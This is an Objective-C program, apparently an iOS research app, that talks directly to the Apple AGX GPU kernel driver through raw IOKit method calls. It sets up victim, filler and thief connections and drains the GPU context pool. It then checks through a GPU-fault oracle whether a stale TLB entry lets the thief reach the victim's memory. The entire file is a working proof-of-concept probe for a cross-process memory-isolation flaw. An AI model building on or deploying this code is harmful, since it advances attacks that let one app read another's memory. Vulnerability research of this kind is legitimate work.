#import <Metal/Metal.h>
#import <IOKit/IOKitLib.h>
#include <stdio.h>
#include <stdint.h>
#include <string.h>
#include <unistd.h>
#include <stdarg.h>
#include <time.h>
#include <sys/time.h>
#include <mach/mach.h>
#include <mach/vm_region.h>

static FILE* lf = NULL;
static void logline(const char* fmt, ...) {
    char buf[2048]; va_list ap; va_start(ap, fmt); vsnprintf(buf, sizeof(buf), fmt, ap); va_end(ap);
    fprintf(stderr, "%s", buf);
    if (lf) { fprintf(lf, "%s", buf); fflush(lf); }
}

static double nowSec(void) {
    struct timeval tv; gettimeofday(&tv, NULL);
    return (double)tv.tv_sec + (double)tv.tv_usec / 1e6;
}

static uint64_t rwRegionLen(const void* p) {
    uint64_t cur = (uint64_t)p, total = 0;
    for (int i = 0; i < 64; i++) {
        vm_address_t a = cur; vm_size_t sz = 0;
        vm_region_basic_info_data_64_t info; mach_msg_type_number_t c = VM_REGION_BASIC_INFO_COUNT_64; mach_port_t port;
        if (vm_region_64(mach_task_self(), &a, &sz, VM_REGION_BASIC_INFO_64, (vm_region_info_t)&info, &c, &port) != KERN_SUCCESS) break;
        if (a != cur || !(info.protection & VM_PROT_READ) || !(info.protection & VM_PROT_WRITE)) break;
        total += sz; cur += sz;
    }
    return total;
}

struct RawConn {
    io_connect_t c;
    uint64_t qid;
    uint32_t ridA, ridB;
    uint64_t vaA, vaB;
    uint64_t ownVA, ownCPU;
    uint32_t ownRid;
    uint64_t ownSize;
    uint64_t cpuMapped;
};

static int openRaw(io_service_t svc, RawConn* rc, uint64_t ownSize) {
    memset(rc, 0, sizeof(*rc));
    rc->ownSize = ownSize;
    kern_return_t kr = IOServiceOpen(svc, mach_task_self(), 1, &rc->c);
    if (kr != KERN_SUCCESS) return -1;
    uint8_t qIn[0x410] = {0}, qOut[16] = {0}; size_t qOutSz = 16;
    IOConnectCallMethod(rc->c, 6, NULL, 0, qIn, 0x410, NULL, NULL, qOut, &qOutSz);
    rc->qid = *(uint64_t*)qOut;
    uint64_t nsIn[2] = {0x100, 0x28}; uint8_t nOut[16] = {0}; size_t nOutSz = 16;
    IOConnectCallMethod(rc->c, 14, nsIn, 2, NULL, 0, NULL, NULL, nOut, &nOutSz);
    uint64_t nqId = *(uint32_t*)(nOut + 8);
    uint64_t bIn[2] = {rc->qid, nqId};
    IOConnectCallMethod(rc->c, 24, bIn, 2, NULL, 0, NULL, NULL, NULL, NULL);
    uint64_t in2[2] = {1, 0x10000}; uint8_t oA[16] = {0}, oB[16] = {0}; size_t sA = 16, sB = 16;
    IOConnectCallMethod(rc->c, 12, in2, 2, NULL, 0, NULL, NULL, oA, &sA);
    IOConnectCallMethod(rc->c, 12, in2, 2, NULL, 0, NULL, NULL, oB, &sB);
    rc->vaA = *(uint64_t*)oA; rc->ridA = *(uint32_t*)(oA + 12);
    rc->vaB = *(uint64_t*)oB; rc->ridB = *(uint32_t*)(oB + 12);
    uint8_t rIn[0x68] = {0};
    const uint8_t baseBytes[] = {0x00,0,0,0,0,0,0,0, 1,0,1,0,1,0,0,0, 1,1,0,1,0x30,0x04};
    memcpy(rIn, baseBytes, sizeof(baseBytes));
    *(uint64_t*)(rIn + 0x38) = ownSize; *(uint64_t*)(rIn + 0x40) = ownSize; *(uint64_t*)(rIn + 0x48) = ownSize;
    uint8_t rOut[0x200] = {0}; size_t rOutSz = 0x200;
    kern_return_t kr8 = IOConnectCallMethod(rc->c, 8, NULL, 0, rIn, 0x68, NULL, NULL, rOut, &rOutSz);
    if (kr8 != KERN_SUCCESS) return -2;
    rc->ownVA = *(uint64_t*)rOut; rc->ownCPU = *(uint64_t*)(rOut + 0x08);
    rc->ownRid = *(uint32_t*)(rOut + 0x24);
    rc->cpuMapped = rc->ownCPU ? rwRegionLen((void*)rc->ownCPU) : 0;
    return 0;
}

// Submit compA with all 8 direct-VA slots repointed to targetVA.
// Slot layout: [u32 va_low][u16 va_high][u16 type=0x100]
static uint64_t submitAt(RawConn* rc, const uint8_t* compA, uint64_t targetVA) {
    uint8_t blk[0x404];
    memset(blk, 0, sizeof(blk));
    memcpy(blk, compA, 0x404);
    const uint32_t vaOffs[8] = {0xc8,0x120,0x128,0x138,0x140,0x148,0x150,0x340};
    for (int k = 0; k < 8; k++) {
        uint64_t slot = (targetVA & 0xffffffffffffULL) | (0x100ULL << 48);
        *(uint64_t*)(blk + 0xac + vaOffs[k]) = slot;
    }
    memset((void*)rc->vaA, 0, 0x4000);
    memset((void*)rc->vaB, 0, 0x1000);
    memcpy((void*)rc->vaA, blk, 0x404);
    uint8_t* b = (uint8_t*)rc->vaB;
    *(uint32_t*)(b + 8) = 1; *(uint32_t*)(b + 12) = 0x80000000;
    *(uint32_t*)(b + 0x18) = 0xac; *(uint32_t*)(b + 0x1c) = 0x404;
    *(uint32_t*)(b + 0x20) = 0; *(uint32_t*)(b + 0x2c) = 0;
    uint8_t rec[0x40] = {0};
    *(uint32_t*)rec = rc->ridA; *(uint32_t*)(rec + 4) = rc->ridB;
    uint64_t si[4] = {rc->qid, 0, 1, 0x40}; uint64_t so[1] = {0}; uint32_t soc = 1;
    IOConnectCallMethod(rc->c, 25, si, 4, rec, 0x40, so, &soc, NULL, NULL);
    return so[0];
}

static void runExperiment() {
    NSString *docs = NSSearchPathForDirectoriesInDomains(NSDocumentDirectory, NSUserDomainMask, YES).firstObject;
    lf = fopen([[docs stringByAppendingPathComponent:@"tlb_oracle.log"] UTF8String], "w");
    NSBundle* mb = [NSBundle mainBundle];
    NSData* dA = [NSData dataWithContentsOfFile:[mb pathForResource:@"compA" ofType:@"bin"]];
    const uint8_t* pA = (const uint8_t*)dA.bytes;
    logline("TLB_ORACLE begin wall=%.6f\n", nowSec());
    io_service_t svc = IOServiceGetMatchingService(kIOMainPortDefault, IOServiceMatching("AGXAcceleratorG18P"));

    // ---- Phase A/B: validate the fault oracle on FRESH connections (no steal yet) ----
    // A: target VA inside our own mapped resource  -> expect NO GPU fault
    // B: target VA beyond our mapped resource      -> expect GPU fault
    {
        RawConn a;
        int r = openRaw(svc, &a, 0x100000); // 1MB
        logline("A open=%d ownVA=%#llx ownSize=%#llx cpuMapped=%llu\n", r,
                (unsigned long long)a.ownVA, (unsigned long long)a.ownSize, (unsigned long long)a.cpuMapped);
        if (r == 0) {
            uint64_t tv = a.ownVA + 0x1000; // mapped
            double t = nowSec();
            uint64_t s = submitAt(&a, pA, tv);
            logline("A_SUBMIT wall=%.6f targetVA=%#llx (MAPPED) status=%llu\n", t, (unsigned long long)tv, (unsigned long long)s);
            usleep(600 * 1000);
        }
    }
    {
        RawConn b;
        int r = openRaw(svc, &b, 0x10000); // 64KB
        logline("B open=%d ownVA=%#llx ownSize=%#llx cpuMapped=%llu\n", r,
                (unsigned long long)b.ownVA, (unsigned long long)b.ownSize, (unsigned long long)b.cpuMapped);
        if (r == 0) {
            uint64_t tv = b.ownVA + 0x100000; // 1MB offset, NOT mapped in 64KB resource
            double t = nowSec();
            uint64_t s = submitAt(&b, pA, tv);
            logline("B_SUBMIT wall=%.6f targetVA=%#llx (UNMAPPED) status=%llu\n", t, (unsigned long long)tv, (unsigned long long)s);
            usleep(600 * 1000);
        }
    }
    logline("ORACLE_VALIDATION done wall=%.6f\n", nowSec());
    usleep(800 * 1000);

    // ---- Phase C: exhaust pool with victim holding a LARGE resource, then steal ----
    // victim (idx 0): 16MB resource, marker at +0x100000 (1MB offset)
    // fillers (idx 1..62): 64KB each, submit once to drain free_stack
    // thief (idx 63): 64KB only -> VA +0x100000 is UNMAPPED for thief but MAPPED for victim.
    //   If a stale GMMU TLB entry tagged with the stolen ctx survives, thief's GPU access
    //   to that VA resolves to VICTIM's physical page => NO fault (vs. phase B which faults).
    static RawConn conns[64];
    int vr = openRaw(svc, &conns[0], 0x1000000); // 16MB victim
    logline("VICTIM open=%d ownVA=%#llx ownSize=%#llx cpuMapped=%llu\n", vr,
            (unsigned long long)conns[0].ownVA, (unsigned long long)conns[0].ownSize,
            (unsigned long long)conns[0].cpuMapped);
    if (vr != 0) { logline("VICTIM open failed\n"); fclose(lf); _exit(1); }

    uint64_t markerOff = 0x100000;
    if (markerOff + 256 <= conns[0].cpuMapped) {
        uint32_t* mp = (uint32_t*)(conns[0].ownCPU + markerOff);
        for (int i = 0; i < 64; i++) mp[i] = 0xCAFE0000 | i;
        logline("VICTIM marker at ownCPU+%#llx: %08x %08x\n", markerOff, mp[0], mp[1]);
    }
    // Warm the victim's GART/GMMU TLB by submitting at the marker VA (mapped for victim).
    {
        uint64_t tv = conns[0].ownVA + markerOff;
        double t = nowSec();
        uint64_t s = submitAt(&conns[0], pA, tv);
        logline("VICTIM_WARM wall=%.6f targetVA=%#llx status=%llu\n", t, (unsigned long long)tv, (unsigned long long)s);
        usleep(300 * 1000);
    }

    for (int i = 1; i < 63; i++) {
        int r = openRaw(svc, &conns[i], 0x10000);
        if (r != 0) { logline("filler %d open fail %d\n", i, r); break; }
        uint64_t tv = conns[i].ownVA + 0x1000;
        double t = nowSec();
        uint64_t s = submitAt(&conns[i], pA, tv);
        logline("FILLER %d wall=%.6f status=%llu\n", i, t, (unsigned long long)s);
        usleep(70 * 1000);
    }
    logline("POOL_DRAINED wall=%.6f\n", nowSec());
    usleep(700 * 1000);

    RawConn thief;
    int tr = openRaw(svc, &thief, 0x10000); // 64KB thief
    logline("THIEF open=%d ownVA=%#llx ownSize=%#llx cpuMapped=%llu\n", tr,
            (unsigned long long)thief.ownVA, (unsigned long long)thief.ownSize,
            (unsigned long long)thief.cpuMapped);
    if (tr != 0) { logline("THIEF open failed\n"); fclose(lf); _exit(1); }

    // First submit: normal pool_alloc path (this is the one that steals).
    {
        uint64_t tv = thief.ownVA + 0x1000; // mapped for thief
        double t = nowSec();
        uint64_t s = submitAt(&thief, pA, tv);
        logline("THIEF_STEAL wall=%.6f targetVA=%#llx (MAPPED) status=%llu\n", t, (unsigned long long)tv, (unsigned long long)s);
        usleep(700 * 1000);
    }
    // Second submit: the probe. VA is UNMAPPED for thief but was MAPPED for victim under the stolen ctx.
    {
        uint64_t tv = thief.ownVA + markerOff;
        double t = nowSec();
        uint64_t s = submitAt(&thief, pA, tv);
        logline("THIEF_PROBE wall=%.6f targetVA=%#llx (UNMAPPED-for-thief / was-VICTIM-mapped) status=%llu\n",
                t, (unsigned long long)tv, (unsigned long long)s);
        usleep(900 * 1000);
    }
    // Third submit: repeat probe to see if behavior is stable.
    {
        uint64_t tv = thief.ownVA + markerOff;
        double t = nowSec();
        uint64_t s = submitAt(&thief, pA, tv);
        logline("THIEF_PROBE2 wall=%.6f targetVA=%#llx status=%llu\n", t, (unsigned long long)tv, (unsigned long long)s);
        usleep(900 * 1000);
    }
    // Control on a brand-new connection after everything: same unmapped VA, fresh ctx.
    {
        RawConn ctl;
        int r = openRaw(svc, &ctl, 0x10000);
        if (r == 0) {
            uint64_t tv = ctl.ownVA + markerOff;
            double t = nowSec();
            uint64_t s = submitAt(&ctl, pA, tv);
            logline("CONTROL_POST wall=%.6f targetVA=%#llx (UNMAPPED, fresh ctx) status=%llu\n",
                    t, (unsigned long long)tv, (unsigned long long)s);
            usleep(900 * 1000);
        }
    }

    // Re-read victim marker (CPU side) to confirm it was not clobbered.
    if (markerOff + 256 <= conns[0].cpuMapped) {
        uint32_t* vp = (uint32_t*)(conns[0].ownCPU + markerOff);
        logline("VICTIM_FINAL marker: %08x %08x %08x %08x\n", vp[0], vp[1], vp[2], vp[3]);
    }
    logline("TLB_ORACLE done wall=%.6f\n", nowSec());
    fclose(lf); lf = NULL;
    _exit(0);
}

int main() {
    @autoreleasepool {
        dispatch_async(dispatch_get_global_queue(QOS_CLASS_USER_INITIATED, 0), ^{
            runExperiment();
        });
        CFRunLoopRun();
        return 0;
    }
}
